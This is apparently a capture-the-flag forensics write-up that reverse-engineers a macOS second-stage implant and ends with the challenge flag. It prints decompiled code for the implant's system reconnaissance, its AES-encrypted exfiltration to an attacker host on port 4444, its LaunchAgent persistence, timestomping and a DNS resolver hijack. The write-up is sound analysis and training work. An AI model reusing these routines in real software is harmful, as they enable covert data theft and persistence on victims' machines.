## Rosetta III

### Carried over from Rosetta II

The beacon didn't stop at encrypting files. Partway through its run it reached out to `192.168.72.100:8080`, pulled down a second bundle, `SystemUpdate.app`, wrote it to Jonathan's Desktop, made it executable, and ad-hoc signed it. Now we reverse that bundle, then close the timeline with two things the binary alone won't tell us.

Same E01, same `shell.py`.

### Pulling the second stage

The app is on the Desktop:

```
/Users/j.whitfield/Library/Application Support/.com.apple.mdworker$ cd ../../..
/Users/j.whitfield$ cd Desktop
/Users/j.whitfield/Desktop$ ls
  f       6148  .DS_Store
  f          0  .localized
  d          0  SystemUpdate.app
/Users/j.whitfield/Desktop$ 
```

The executable sits where every Mac app bundle keeps it, `Contents/MacOS/`. No spaces in the path, so `extract` works fine:

```
/Users/j.whitfield/Library/Application Support/.com.apple.mdworker$ cd ../../..
/Users/j.whitfield$ cd Desktop
/Users/j.whitfield/Desktop$ ls
  f       6148  .DS_Store
  f          0  .localized
  d          0  SystemUpdate.app
/Users/j.whitfield/Desktop$ cd SystemUpdate.app
/Users/j.whitfield/Desktop/SystemUpdate.app$ 
/Users/j.whitfield/Desktop/SystemUpdate.app$ ls
  d          0  Contents
/Users/j.whitfield/Desktop/SystemUpdate.app$ cd Contents
/Users/j.whitfield/Desktop/SystemUpdate.app/Contents$ ls
  f        451  Info.plist
  d          0  MacOS
  d          0  _CodeSignature
/Users/j.whitfield/Desktop/SystemUpdate.app/Contents$ cd MacOS
/Users/j.whitfield/Desktop/SystemUpdate.app/Contents/MacOS$ ls
  f     109312  SystemUpdate
/Users/j.whitfield/Desktop/SystemUpdate.app/Contents/MacOS$ extract SystemUpdate /tmp/SystemUpdate
  -> /tmp/SystemUpdate (109312 bytes)
/Users/j.whitfield/Desktop/SystemUpdate.app/Contents/MacOS$ 
```

```
pineapple@pineapple ~ % file /tmp/SystemUpdate
/tmp/SystemUpdate: Mach-O 64-bit executable arm64
```

Another ARM64 Mach-O. Into the disassembler.

### SystemUpdate

Open `start` in IDA. `SystemUpdate` is the second-stage recon and exfil component.

Its obfuscated constants decode to:
- the attacker address `192.168.72.100`
- the LaunchAgent label `com.apple.systemupdate`
- the service name `com.apple.haldenbrook-vpn`
- the domain `haldenbrook.internal`
- `/var/tmp/`
- `.sysinfo`
- `.updated`
- the binary name `SystemUpdate`

#### Reconnaissance

The first part of `start` decodes the strings and builds the recon modules:

```c
sub_100000F54(v49, &unk_10000C7BC);
sub_100000F88(v48, &unk_10000C7CA);
sub_100000FBC(v47, &unk_10000C7E0);
sub_100000FF0(v46, &unk_10000C7F9);
sub_100001024(v45, &unk_10000C80D);
sub_100001024(v44, &unk_10000C815);
sub_100001058(v43, &unk_10000C81D);
sub_10000108C(v42, &unk_10000C829);
sub_1000010C0(&__str, v49);
sub_1000011C0(&v38, v48);
sub_1000012C0(&v37, v47);
sub_1000013C0(&v36, v46);
sub_1000014C0(&v35, v45);
sub_1000014C0(&v34, v44);
sub_1000015C0(&v33, v43);
sub_1000016C0(&v32, v42);
sub_1000017C0();
sub_1000017EC(v30);
sub_100001874(v30);
sub_1000018FC(v30);
sub_100001984(v30);
sub_100001A0C(v30);
sub_100001A94(v30);
sub_100001B1C(&v29, v30);
```

The decoded labels and imported APIs identify the collected fields as:

- hostname via `gethostname`
- username via `getpwuid(getuid())`
- macOS version via `sysctlbyname("kern.osproductversion")`, with `uname` as a fallback
- hardware model via `sysctlbyname("hw.model")`
- platform serial number via `ioreg` executed through `popen`
- the first active, non-loopback IPv4 address via `getifaddrs`

The report also contains UID, effective UID, and PID values. Its embedded format markers are `--- RECON ---` and `--- END ---`.

> report-building loop in `sub_100001B1C`:
```c
sub_100002BE4(v23, "--- RECON ---\n");
v22[1] = a1;
v22[0] = sub_100002C2C(a1);
v21 = sub_100002C5C(a1);
while ((sub_100002C8C(v22, &v21) & 1) != 0) {
  v20 = sub_100002CBC(v22);
  v2 = sub_100002D20(v20);
  (*(void (__fastcall **)(std::string *__return_ptr))
      (*(_QWORD *)v2 + 16LL))(&v19);
  v16 = sub_100002CD4(v23, &v19);
  v15 = sub_100002BE4(v16, ": ");
  v3 = sub_100002D20(v20);
  (*(void (__fastcall **)(std::string *__return_ptr))
      (*(_QWORD *)v3 + 24LL))(&v18);
  v14 = sub_100002CD4(v15, &v18);
  sub_100002BE4(v14, "\n");
  sub_100002D48(v22);
}
sub_100002BE4(v23, "uid: ");
v12 = getuid();
v11 = std::ostream::operator<<(v13, v12);
sub_100002BE4(v11, "\n");
sub_100002BE4(v23, "euid: ");
v9 = geteuid();
v8 = std::ostream::operator<<(v10, v9);
sub_100002BE4(v8, "\n");
sub_100002BE4(v23, "pid: ");
v6 = getpid();
v5 = std::ostream::operator<<(v7, v6);
sub_100002BE4(v5, "\n");
sub_100002BE4(v23, "--- END ---\n");
```

The virtual calls at offsets `0x10` and `0x18` retrieve each module's label and value.
Each entry is serialized as `label: value`, followed by the process identity fields.

#### Local reconnaissance dump

The report is written to `/var/tmp/.sysinfo`, and a timestamp marker is written to `/var/tmp/.updated`:

```c
sub_100001DC8(&v27, &v32, &v35);
sub_100001EFC(v28, &v27);
std::string::~string(&v27);
sub_100001F30(v28, &v29);

sub_100001DC8(&v26, &v32, &v34);
v0 = (const char *)sub_100001F98(&v26);
v25 = fopen(v0, "w");
if (v25) {
  fprintf(v25, "%ld\n", 1792497600);
  fclose(v25);
}
```

The first path construction joins `/var/tmp/` with `.sysinfo`, the second with `.updated`. The report itself is stored in plaintext in the first file.

#### Encrypted exfiltration

The report is transformed with a hardcoded AES cipher and sent to the same attacker host on TCP port `4444`:

```c
sub_100001FBC(v41, &unk_10000C832, &unk_10000C852);
v7 = (const char *)sub_100001F98(&v29);
v1 = sub_100002158(&v29);
sub_100001FF8(v24, v41, v7, v1);
if ((sub_1000021AC(v24) & 1) == 0) {
  std::string::basic_string(&v22, &__str);
  sub_1000021D0(v23, &v22, 4444);
  std::string::~string(&v22);
  v6 = sub_100002324();
  v2 = sub_10000234C(v24);
  sub_10000220C(v23, v6, v2);
  sub_10000236C(v23);
}
```

- `sub_100001FF8` produces the ciphertext
- `sub_1000021AC` checks that the result is non-empty
- and the final calls send the raw ciphertext over a new TCP connection.

The binary contains the printable key string `HaldenbrookExfil2026C2KeyData!!!` and a 16-byte IV in its constant data.

The encryption subroutine confirms AES-256-CBC with PKCS#7 padding:

```c
key = (void *)sub_10000490C(a1);
iv = (void *)sub_100004920(a1 + 32);
dataOut = (void *)sub_100002324(v14);
dataOutAvailable = sub_10000234C(v14);
if (CCCrypt(0, 0, 1u, key, 0x20u, iv,
            dataIn, dataInLength, dataOut, dataOutAvailable,
            &dataOutMoved)) {
  sub_100004934(a4);
} else {
  sub_100004960(v14, dataOutMoved);
  sub_1000049EC(a4, v14);
}
```

The raw-send helper creates a fresh IPv4 TCP socket, connects to the address and port stored in the transport object, sends the ciphertext, and closes the socket:

```c
result = socket(2, 1, 0);
v6 = result;
if ((result & 0x80000000) == 0) {
  *(_QWORD *)&v9.sa_len = 512;
  *(_QWORD *)&v9.sa_data[6] = 0;
  *(_WORD *)v9.sa_data = sub_100006544(
      (unsigned __int16)*(_DWORD *)(a1 + 32));
  v4 = (const char *)sub_100001F98(a1 + 8);
  inet_pton(2, v4, &v9.sa_data[2]);
  if (!connect(v6, &v9, 0x10u))
    send(v6, a2, a3, 0);
  return close(v6);
}
```

The exfil key is `HaldenbrookExfil2026C2KeyData!!!` and the endpoint is `192.168.72.100:4444`.

#### Persistence

The process resolves the current user's home directory and installs itself as `SystemUpdate` under the user's Application Support directory:

```c
v5 = getuid();
v21 = getpwuid(v5);
if (v21 && v21->pw_dir)
  sub_100002398(&v20, v21->pw_dir);
else
  sub_100002398(&v20, "/tmp");

if (v21 && v21->pw_dir) {
  sub_1000023CC(&v19, &v38, &v20);
  v3 = sub_1000024D8(&v19);
  (*(void (__fastcall **)(__int64))(*(_QWORD *)v3 + 16LL))(v3);
  sub_100002500(&v19);
}
```

The decoded LaunchAgent label is `com.apple.systemupdate`. Its plist uses `RunAtLoad` and `KeepAlive`, points to the copied `SystemUpdate` executable, and is loaded with `launchctl load -w`.

`sub_1000023CC` allocates and initializes the persistence object with the decoded label and home directory:

```c
v4 = operator new(0x50u);
std::string::basic_string(&v6, v8);
std::string::basic_string(&v5, v7);
sub_10000B2FC(v4, &v6, &v5);
sub_10000B338(a3, v4);
```

The actual file copy and plist-writing operations are behind the virtual call at `(*(_QWORD *)v3 + 16LL)` in `start`. `sub_1000024D8` is only a vtable accessor:

```c
__int64 __fastcall sub_1000024D8(__int64 a1)
{
  return *(_QWORD *)sub_10000BE68(a1);
}

__int64 __fastcall sub_10000BE68(__int64 a1)
{
  return a1;
}
```

The real persistence implementation is the function at `0x10000B5E4`, called through the vtable entry at offset `0x10`.

The persistence routine constructs the destination paths, copies the running executable, creates the LaunchAgent plist, and loads it:

```c
sub_100002648(&v18, a1 + 32, "/Library/Application Support/");
sub_100002608((__int64)&v18, a1 + 8, (__int64)&v19);
sub_100002648(&v17, &v19, "/SystemUpdate");
sub_100002648(&v14, a1 + 32, "/Library/LaunchAgents/");
sub_100002608((__int64)&v14, a1 + 8, (__int64)&v15);
sub_100002764(&v16, &v15, ".plist");

mkdir(sub_100001F98(&v19), 0x1EDu);
copyfile(sub_100001F98(a1 + 56), sub_100001F98(&v17), nullptr, 8u);
chmod(sub_100001F98(&v17), 0x1EDu);
v13 = fopen(sub_100001F98(&v16), "w");
if (v13) {
  fprintf(v13,
    "<plist version=\"1.0\"><dict>\n"
    "  <key>Label</key><string>%s</string>\n"
    "  <key>ProgramArguments</key><array><string>%s</string></array>\n"
    "  <key>RunAtLoad</key><true/>\n"
    "  <key>KeepAlive</key><true/>\n"
    "</dict></plist>\n",
    sub_100001F98(a1 + 8), sub_100001F98(&v17));
  fclose(v13);
  std::operator+<char>(&v10, "launchctl load -w \"", &v16);
  sub_100002764(&v11, &v10, "\" >/dev/null 2>&1");
  system(sub_100001F98(&v11));
}
```

The copied executable is placed at `~/Library/Application Support/com.apple.systemupdate/SystemUpdate`, and the
plist is placed at `~/Library/LaunchAgents/com.apple.systemupdate.plist`. Both the executable and its containing directory are created with mode `0755`.

#### Timestamp manipulation

After installation, `start` backdates the Application Support directory, the copied executable, the LaunchAgent plist, and the two `/var/tmp` report files:

```c
sub_100002648(&v17, &v20, "/Library/Application Support/");
sub_100002608(&v18, &v17, &v38);
sub_10000252C(&v18, 1792497600);

sub_100002648(&v10, &v20, "/Library/LaunchAgents/");
sub_100002608(&v11, &v10, &v38);
sub_100002764(&v12, &v11, ".plist");
sub_10000252C(&v12, 1792497900);

sub_100001DC8(&v9, &v32, &v35);
sub_10000252C(&v9, 1792501200);
sub_100001DC8(&v8, &v32, &v34);
sub_10000252C(&v8, 1792501200);
```

The base timestamp `1792497600` corresponds to late October 2026, with subsequent offsets applied to the child files.

#### DNS manipulation

Finally, the binary creates a resolver entry for `haldenbrook.internal` that points to `192.168.72.100`:

```c
sub_1000027A4(&v37, &v36, &__str);
```

The resolver helper does the write directly:

```c
mkdir("/etc/resolver", 0x1EDu);
sub_100002398(&v6, "/etc/resolver/");
sub_100002608((__int64)&v6, v9, (__int64)&v7);
v5 = fopen(sub_100001F98(&v7), "w");
if (v5) {
  fprintf(v5, "nameserver %s\n", sub_100001F98(v8));
  fclose(v5);
}
```

The file written is `/etc/resolver/haldenbrook.internal`, and its contents point every lookup for that domain at the attacker.

### Confirming the hijack on disk

The resolver write survives on the image. It isn't deleted like the key file was, so a plain read confirms the path and the nameserver in one step:

```
/Users/j.whitfield$ cat /private/etc/resolver/haldenbrook.internal
nameserver 192.168.72.100

/Users/j.whitfield$ 
```

`/etc` is a symlink to `/private/etc`, which is why the real path on the Data volume is `/private/etc/resolver/haldenbrook.internal`. The flag uses the logical path the malware wrote, `/etc/resolver/haldenbrook.internal`. The single `nameserver 192.168.72.100` line matches the exfil host and confirms the endpoint found during reversing.

### The timestamps don't hold up

The implant works hard to look old. Its timestamp routine backdates the bundle, the copied binary, the plist, and the `/var/tmp` files to `1792497600`, which is 20 October 2026. If you trust the file times, the whole thing predates the LDAP tampering from Rosetta I by over a month, and the incident makes no sense.

The catch is which timestamps it can actually move. On APFS, userspace can rewrite the birth time and the modify/access times, and `setattrlist`/`utimes` is exactly what this code does. What it cannot touch is `ctime`, the inode change time. `ctime` is owned by the kernel and updates on every metadata change, including the stomp itself. So each call that fakes the other three timestamps leaves a fresh, real `ctime` behind. The faked times say October; `ctime` says when the stomp ran.

Read the bundle binary's times straight off the image:

```
/Users/j.whitfield$ info Desktop/SystemUpdate.app/Contents/MacOS/SystemUpdate 
  size=109312  btime=2026-10-20 12:01:00+00:00  mtime=2026-10-20 12:01:00+00:00  ctime=2026-12-09 16:44:20.328074+00:00  atime=2026-12-09 16:44:51.051669+00:00
/Users/j.whitfield$ 
```

`btime` and `mtime` sit at 20 October 2026, the planted values. `ctime` reads `2026-12-09 16:44:20` UTC, untouched, which is the real moment the implant unpacked itself onto Jonathan's Desktop. Convert that to an epoch:

```
pineapple@pineapple ~ % python3 -c "import datetime as d;print(int(d.datetime(2026,12,9,16,44,20,tzinfo=d.timezone.utc).timestamp()))"
1796834660
pineapple@pineapple ~ %
```

`1796834660` is the actual creation time the flag wants.

Three agents, one decoy

Rosetta II turned up three LaunchAgents in Jonathan's `Library/LaunchAgents`:

```
/Users/j.whitfield$ ls Library/LaunchAgents
  f        412  com.apple.diagnosticd.plist
  f        437  com.apple.mdworker.plist
  f        448  com.apple.systemupdate.plist
/Users/j.whitfield$ 
```

Two of them are accounted for. `com.apple.mdworker` is the beacon from Rosetta II. `com.apple.systemupdate` is the implant we just finished reversing. That leaves `com.apple.diagnosticd`, and the hint in the brief points right at it: not every persistence mechanism is what it appears to be.

Read its plist and the script it runs:

```
/Users/j.whitfield$ cat Library/LaunchAgents/com.apple.diagnosticd.plist 
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
  <key>Label</key><string>com.apple.diagnosticd</string>
  <key>ProgramArguments</key><array><string>/bin/bash</string><string>/var/tmp/.diagnosticd</string></array>
  <key>RunAtLoad</key><true/>
  <key>KeepAlive</key><true/>
</dict></plist>

/Users/j.whitfield$ 
```
```
/Users/j.whitfield$ cat /private/var/tmp/.diagnosticd
#!/bin/bash
LOG="/var/tmp/.diag"
while true; do
  echo "--- $(date +%s) ---" >> "$LOG"
  system_profiler SPHardwareDataType SPNetworkDataType >> "$LOG" 2>/dev/null
  sleep 3600
done

/Users/j.whitfield$ 
```

It's a loop. Every hour it runs `system_profiler SPHardwareDataType SPNetworkDataType` and appends the output to `/var/tmp/.diag`. No network, no encryption, no exfil, no DNS write. Nothing it gathers goes anywhere. It exists to be found: a persistent agent with an Apple-looking label that burns an analyst's time and draws attention off the two agents that actually do the work. Its plist is also stomped to the earliest date of the three (1 October 2026), which helps it read as a long-standing part of the system.

The decoy's label is `com.apple.diagnosticd`.

### The flag

Everything the flag asks for, in order.

AES key for exfiltration: `HaldenbrookExfil2026C2KeyData!!!`, the hardcoded 32-byte key string in `SystemUpdate`.

DNS hijack file: `/etc/resolver/haldenbrook.internal`, written by the implant and still on the image.

Exfiltration endpoint: `192.168.72.100:4444`.

Actual creation time of the bundle: `1796834660`, the binary's `ctime`, which the timestomp couldn't fake.

Decoy LaunchAgent label: `com.apple.diagnosticd`, the harmless `system_profiler` loop.

```
nite{HaldenbrookExfil2026C2KeyData!!!_/etc/resolver/haldenbrook.internal_192.168.72.100:4444_1796834660_com.apple.diagnosticd}
```
